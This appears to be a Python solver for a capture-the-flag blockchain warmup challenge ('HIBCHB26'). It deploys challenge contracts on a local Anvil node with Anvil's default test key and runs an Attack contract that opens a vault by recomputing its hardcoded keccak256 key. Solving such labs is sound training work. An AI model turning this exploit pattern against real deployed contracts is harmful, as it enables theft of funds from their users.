import sys
from pathlib import Path

from solcx import (
    compile_standard,
    get_installed_solc_versions,
    install_solc,
)
from web3 import Web3


RPC_URL = "http://127.0.0.1:8545"
SOLC_VERSION = "0.8.20"

# Private key akun pertama bawaan Anvil.
PRIVATE_KEY = (
    "0xac0974bec39a17e36ba4a6b4d238ff944"
    "bacb478cbed5efcae784d7bf4f2ff80"
)

ATTACK_SOURCE = """
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

interface IWarmupVault {
    function open(bytes32 key) external;
}

contract Attack {
    constructor(address target) {
        bytes32 key = keccak256(
            abi.encodePacked("HIBCHB26 warmup")
        );

        IWarmupVault(target).open(key);
    }
}
"""


def find_project_root() -> Path:
    """
    Mendukung dua lokasi:

    challenge-eth/solve.py
    challenge-eth/solver/solve.py
    """
    script_dir = Path(__file__).resolve().parent

    candidates = [
        script_dir,
        script_dir.parent,
    ]

    for candidate in candidates:
        setup_file = candidate / "contracts" / "Setup.sol"
        vault_file = candidate / "contracts" / "Vault.sol"

        if setup_file.is_file() and vault_file.is_file():
            return candidate

    checked = "\n".join(
        f"  - {path / 'contracts'}"
        for path in candidates
    )

    raise FileNotFoundError(
        "Folder contracts yang berisi Setup.sol dan Vault.sol "
        f"tidak ditemukan.\nLokasi yang diperiksa:\n{checked}"
    )


def load_sources(project_root: Path) -> dict:
    setup_path = project_root / "contracts" / "Setup.sol"
    vault_path = project_root / "contracts" / "Vault.sol"

    return {
        "contracts/Setup.sol": {
            "content": setup_path.read_text(encoding="utf-8"),
        },
        "contracts/Vault.sol": {
            "content": vault_path.read_text(encoding="utf-8"),
        },
        "solver/Attack.sol": {
            "content": ATTACK_SOURCE,
        },
    }


def compile_contracts(project_root: Path) -> dict:
    installed = {
        str(version)
        for version in get_installed_solc_versions()
    }

    if SOLC_VERSION not in installed:
        print(f"[*] Installing solc {SOLC_VERSION}")
        install_solc(SOLC_VERSION)
    else:
        print(f"[*] Menggunakan solc {SOLC_VERSION}")

    return compile_standard(
        {
            "language": "Solidity",
            "sources": load_sources(project_root),
            "settings": {
                "optimizer": {
                    "enabled": True,
                    "runs": 200,
                },
                "outputSelection": {
                    "*": {
                        "*": [
                            "abi",
                            "evm.bytecode.object",
                        ]
                    }
                },
            },
        },
        solc_version=SOLC_VERSION,
        allow_paths=str(project_root),
    )


def get_artifact(
    compiled: dict,
    source_name: str,
    contract_name: str,
) -> tuple[list, str]:
    try:
        artifact = compiled["contracts"][source_name][contract_name]
    except KeyError as error:
        raise RuntimeError(
            f"Kontrak tidak ditemukan: "
            f"{source_name}:{contract_name}"
        ) from error

    abi = artifact["abi"]
    bytecode = artifact["evm"]["bytecode"]["object"]

    if not bytecode:
        raise RuntimeError(
            f"Bytecode kosong untuk "
            f"{source_name}:{contract_name}"
        )

    return abi, bytecode


def send_transaction(
    web3: Web3,
    transaction: dict,
):
    account = web3.eth.account.from_key(PRIVATE_KEY)
    signed = account.sign_transaction(transaction)

    raw_transaction = getattr(
        signed,
        "raw_transaction",
        None,
    )

    # Kompatibilitas dengan Web3 versi lama.
    if raw_transaction is None:
        raw_transaction = getattr(
            signed,
            "rawTransaction",
            None,
        )

    if raw_transaction is None:
        raise RuntimeError(
            "Raw signed transaction tidak ditemukan"
        )

    tx_hash = web3.eth.send_raw_transaction(raw_transaction)

    print(f"[+] Transaction : {tx_hash.hex()}")

    receipt = web3.eth.wait_for_transaction_receipt(
        tx_hash,
        timeout=120,
    )

    if receipt.status != 1:
        raise RuntimeError(
            f"Transaction reverted: {tx_hash.hex()}"
        )

    return receipt


def deploy_contract(
    web3: Web3,
    abi: list,
    bytecode: str,
    constructor_args: tuple = (),
) -> str:
    account = web3.eth.account.from_key(PRIVATE_KEY)

    contract = web3.eth.contract(
        abi=abi,
        bytecode=bytecode,
    )

    constructor = contract.constructor(*constructor_args)

    estimated_gas = constructor.estimate_gas(
        {
            "from": account.address,
        }
    )

    transaction = constructor.build_transaction(
        {
            "from": account.address,
            "nonce": web3.eth.get_transaction_count(
                account.address,
                "pending",
            ),
            "chainId": web3.eth.chain_id,
            "gas": int(estimated_gas * 1.25),
            "gasPrice": web3.eth.gas_price,
        }
    )

    receipt = send_transaction(web3, transaction)

    if receipt.contractAddress is None:
        raise RuntimeError(
            "Deployment tidak menghasilkan alamat kontrak"
        )

    return Web3.to_checksum_address(
        receipt.contractAddress
    )


def main() -> None:
    project_root = find_project_root()

    print(f"[+] Project root: {project_root}")

    web3 = Web3(
        Web3.HTTPProvider(
            RPC_URL,
            request_kwargs={"timeout": 30},
        )
    )

    if not web3.is_connected():
        raise RuntimeError(
            f"Tidak dapat terhubung ke Anvil: {RPC_URL}"
        )

    account = web3.eth.account.from_key(PRIVATE_KEY)
    balance = web3.eth.get_balance(account.address)

    print(f"[+] RPC         : {RPC_URL}")
    print(f"[+] Chain ID    : {web3.eth.chain_id}")
    print(f"[+] Player      : {account.address}")
    print(
        f"[+] Balance     : "
        f"{web3.from_wei(balance, 'ether')} ETH"
    )

    compiled = compile_contracts(project_root)

    setup_abi, setup_bytecode = get_artifact(
        compiled,
        "contracts/Setup.sol",
        "Setup",
    )

    vault_abi, _ = get_artifact(
        compiled,
        "contracts/Vault.sol",
        "WarmupVault",
    )

    attack_abi, attack_bytecode = get_artifact(
        compiled,
        "solver/Attack.sol",
        "Attack",
    )

    print("\n[*] Deploying Setup...")

    setup_address = deploy_contract(
        web3,
        setup_abi,
        setup_bytecode,
    )

    setup = web3.eth.contract(
        address=setup_address,
        abi=setup_abi,
    )

    target_address = Web3.to_checksum_address(
        setup.functions.TARGET().call()
    )

    initial_solved = setup.functions.isSolved().call()

    print(f"[+] Setup       : {setup_address}")
    print(f"[+] Target      : {target_address}")
    print(f"[+] Solved awal : {initial_solved}")

    if initial_solved:
        raise RuntimeError(
            "Setup sudah solved sebelum exploit dijalankan"
        )

    print("\n[*] Deploying Attack...")

    attack_address = deploy_contract(
        web3,
        attack_abi,
        attack_bytecode,
        (target_address,),
    )

    vault = web3.eth.contract(
        address=target_address,
        abi=vault_abi,
    )

    opened = vault.functions.opened().call()
    solver = vault.functions.solver().call()
    solved = setup.functions.isSolved().call()

    print("\n========== RESULT ==========")
    print(f"[+] Attack      : {attack_address}")
    print(f"[+] Opened      : {opened}")
    print(f"[+] Solver      : {solver}")
    print(f"[+] isSolved    : {solved}")

    if not opened or not solved:
        raise RuntimeError(
            "Exploit gagal: challenge belum solved"
        )

    if solver.lower() != account.address.lower():
        raise RuntimeError(
            "Alamat solver tidak sama dengan player"
        )

    print("[+] HIBCHB26 blockchain warmup solved")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[-] Solver dihentikan")
        sys.exit(130)
    except Exception as error:
        print(f"\n[-] Error: {error}", file=sys.stderr)
        sys.exit(1)
